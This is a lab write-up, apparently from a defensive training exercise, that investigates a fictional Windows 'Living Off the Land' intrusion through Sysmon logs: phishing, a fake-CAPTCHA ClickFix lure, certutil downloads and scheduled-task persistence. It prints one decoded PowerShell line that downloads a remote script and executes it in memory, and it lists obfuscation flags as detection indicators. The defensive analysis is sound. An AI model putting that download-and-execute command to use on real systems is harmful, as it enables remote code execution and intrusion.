# Day-18 Living Off the Land (LOTL) – Windows Attack Investigation

## Overview

This lab focuses on **Living Off the Land (LOTL)**, a cyberattack technique where attackers abuse legitimate, pre-installed operating system tools to perform malicious activities instead of introducing custom malware.

In this investigation, I explored how the GET Bandits compromised Wareville Power Grid by abusing trusted Windows utilities such as PowerShell, certutil.exe, and Windows Scheduled Tasks.

The investigation also demonstrates how attackers use phishing and ClickFix techniques to trick users into executing malicious commands.

The main objective was to understand how legitimate Windows processes can be misused and how SOC analysts can detect suspicious activities through Windows Sysmon event logs.

## Learning Objectives

- Understand Living Off the Land (LOTL) and LOLBins.
- Learn how phishing and ClickFix attacks work.
- Investigate suspicious PowerShell execution.
- Understand Base64-encoded PowerShell commands.
- Analyze Windows Sysmon Event IDs.
- Identify malicious file downloads using legitimate Windows utilities.
- Understand persistence through Scheduled Tasks.
- Correlate process creation, network connections, and file creation events.

---

## 1. Understanding Living Off the Land (LOTL)

Living Off the Land is a technique where attackers use legitimate tools already available on a compromised system to perform malicious activities.

These tools are commonly used by system administrators, which makes malicious activity harder to distinguish from normal administrative operations.

### Examples of LOLBins

| Windows Tool | Legitimate Purpose | Potential Abuse |
|---|---|---|
| PowerShell | Automation and administration | Execute malicious scripts |
| certutil.exe | Certificate management | Download malicious files |
| bitsadmin.exe | Background file transfers | Download attacker-controlled files |
| curl.exe | Data transfer | Retrieve malicious files |
| mshta.exe | Run HTML Applications | Execute malicious content |
| Scheduled Tasks | Automate system tasks | Maintain persistence |

### Why is LOTL Effective?

- Attackers use trusted and digitally signed Windows utilities.
- Traditional signature-based antivirus may fail to recognize suspicious tool usage.
- Malicious activities can blend into normal administrative operations.
- Fileless execution can reduce the amount of evidence left on disk.

**Key Takeaway:** Security analysts should investigate how a legitimate tool is being used, rather than judging a process only by its name or digital signature.

## 2. Phishing and ClickFix Attack

The GET Bandits started the attack using a phishing email disguised as a Winter Paid Leave Program notification.

The victim, Marge Reeves, received an email containing a link to a fake Wareville Paid Leave Claim Portal.

The website displayed a fake CAPTCHA asking the victim to verify that she was human.

However, the CAPTCHA was designed to trick the victim into executing a malicious PowerShell command.

### How the ClickFix Attack Worked

1. The victim opened the phishing link.
2. A fake CAPTCHA appeared on the website.
3. JavaScript copied a malicious PowerShell command to the clipboard.
4. The website instructed the victim to paste and execute the command.
5. The victim opened Windows Run using `Win + R`.
6. The malicious PowerShell command was executed under the victim's account context.

This technique is known as **ClickFix**.

Since the victim was using an Administrator account, the malicious command executed with the privileges available to that account.

**Key Takeaway:** Social engineering can convince users to execute malicious commands themselves, bypassing some traditional security protections.

## 3. Investigating PowerShell Execution

For this investigation, I analyzed the `task3-logs.evtx` file using Windows Event Viewer.

The log contained Sysmon events related to process creation and network connections.

### Important Sysmon Event IDs

| Event ID | Description |
|---|---|
| Event ID 1 | Process Creation |
| Event ID 3 | Network Connection |

### Event ID 1 – Process Creation

The investigation revealed that `explorer.exe` spawned `powershell.exe`.

The PowerShell process executed a Base64-encoded command.

The command was encoded to make it harder to understand during basic log inspection.

### Decoding the PowerShell Command

I learned that Base64-encoded PowerShell commands can be decoded using CyberChef.

The decoding process involves:

- From Base64
- Decode Text
- UTF-16LE (1200) character encoding

After decoding, the command revealed a PowerShell script download operation:

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

The URL is defanged for safety.

### Understanding the Command

| Component | Explanation |
|---|---|
| `IEX` | Invoke-Expression, executes the supplied expression |
| `New-Object` | Creates a new object |
| `Net.WebClient` | Provides functionality for network communication |
| `DownloadString()` | Retrieves text content from a URL |
| `update.ps1` | The PowerShell script being downloaded |

The command downloads a PowerShell script from an external server and executes it directly in memory.

This is an example of **Fileless Execution**.

### Event ID 3 – Network Connection

Event ID 3 helped investigate the network activity generated by the PowerShell process.

Important fields to examine:

- Image
- DestinationIp
- DestinationPort
- Initiated

By correlating Event ID 1 and Event ID 3, an analyst can identify the suspicious process and its communication with external infrastructure.

## 4. Downloading Files Using LOLBins

The downloaded `update.ps1` script was responsible for retrieving the second stage of the attack.

The attackers abused `certutil.exe`, a legitimate Windows certificate management utility, to download another file.

Although certutil.exe has legitimate administrative purposes, it can also be abused by attackers for file transfer operations.

Other Windows utilities that can be misused include:

- `bitsadmin.exe`
- `curl.exe`
- `mshta.exe`

### Investigating the Malicious Download

I analyzed the `task4-logs.evtx` file to investigate the malicious file download.

Three Sysmon Event IDs were important in this investigation:

| Event ID | Description | Investigation Purpose |
|---|---|---|
| 1 | Process Creation | Identify certutil.exe execution and its command-line arguments |
| 3 | Network Connection | Identify communication with the external server |
| 11 | File Created | Identify the downloaded file and its creation location |

### Investigation Process

**Event ID 1 – Process Creation**

Investigate how certutil.exe was executed and examine its command-line arguments.

**Event ID 3 – Network Connection**

Check whether certutil.exe established a connection with the external server.

**Event ID 11 – File Created**

Identify the file created on the Windows system and examine its location.

Correlating these three events provides evidence of the malicious download activity.

**Key Takeaway:** A process name alone is not enough to identify malicious activity. Parent process information, command-line arguments, network connections, and file creation events must be analyzed together.

## 5. Persistence Using Scheduled Tasks

After downloading the second-stage payload (`stage2.exe`), the attackers needed a way to maintain access to the compromised system.

This is known as **Persistence**.

Windows Scheduled Tasks allow programs or commands to execute automatically at a specific time or when a particular event occurs.

For example:

- Running a backup program every night.
- Starting an application when Windows boots.
- Executing a program when a user logs in.

Attackers can abuse this legitimate feature to automatically execute malicious programs.

In this scenario, the GET Bandits created a scheduled task using a name similar to a legitimate Windows Update process.

The task was configured to execute when a user logged in, allowing the malicious program to run again after a reboot.

### Investigating the Malicious Scheduled Task

For this investigation, I analyzed the `task5-logs.evtx` file.

The investigation focused on Sysmon Event ID 1 (Process Creation).

Important details to examine:

- The process responsible for creating the scheduled task.
- Command-line arguments.
- Scheduled task name.
- The program configured to execute.
- The task's execution trigger.

**Key Takeaway:** Scheduled Tasks are legitimate Windows features, but attackers can abuse them to maintain persistence on compromised systems.

## 6. Complete Attack Chain

The investigation revealed how the GET Bandits used legitimate Windows utilities throughout the attack.

| Attack Stage | Technique / Tool | Purpose |
|---|---|---|
| Initial Access | Phishing | Trick the victim into opening a malicious website |
| Execution | ClickFix | Convince the victim to execute a command |
| Execution | PowerShell | Download and execute a script |
| Command Obfuscation | Base64 | Hide the command from basic inspection |
| File Download | certutil.exe | Download the second-stage payload |
| Persistence | Scheduled Tasks | Automatically execute the malicious program after login |

## 7. Key Security Indicators

During this investigation, I learned to recognize several suspicious behaviors:

- `explorer.exe` spawning PowerShell with an unusual command.
- Encoded PowerShell arguments such as `-EncodedCommand`, `-enc`, or `-ec`.
- Hidden execution options such as `-w hidden`.
- No-profile options such as `-nop`.
- PowerShell downloading and executing remote scripts.
- certutil.exe making unexpected external network connections.
- Unexpected file creation in sensitive directories.
- Scheduled tasks with suspicious names or unusual execution triggers.

These indicators should be investigated in context because legitimate administrative activities can sometimes produce similar events.

## 8. Defensive Recommendations

To reduce the risk of LOTL attacks:

1. Avoid using Administrator accounts for everyday activities.
2. Educate employees about phishing and fake CAPTCHA attacks.
3. Monitor suspicious PowerShell execution and encoded commands.
4. Enable Sysmon logging and monitor process creation and network connections.
5. Investigate unusual usage of Windows utilities such as certutil.exe.
6. Monitor scheduled task creation and execution.
7. Use application control and PowerShell security logging where appropriate.
8. Correlate endpoint process activity with network and file system events.

## 9. Conclusion

This investigation helped me understand how attackers can compromise Windows systems without relying on traditional custom malware.

The GET Bandits used phishing and ClickFix to trick a victim into executing a malicious PowerShell command. They then abused legitimate Windows utilities such as PowerShell and certutil.exe to download and execute malicious content.

Finally, they used Scheduled Tasks to maintain persistence on the compromised system.

By analyzing Sysmon Event IDs 1, 3, and 11, I learned how to investigate process creation, network connections, and file creation activities.

**The most important lesson:** A legitimate Windows tool can still be part of a malicious attack. As a SOC analyst, understanding process behavior, command-line arguments, network activity, and event correlation is essential for detecting Living Off the Land attacks.

---

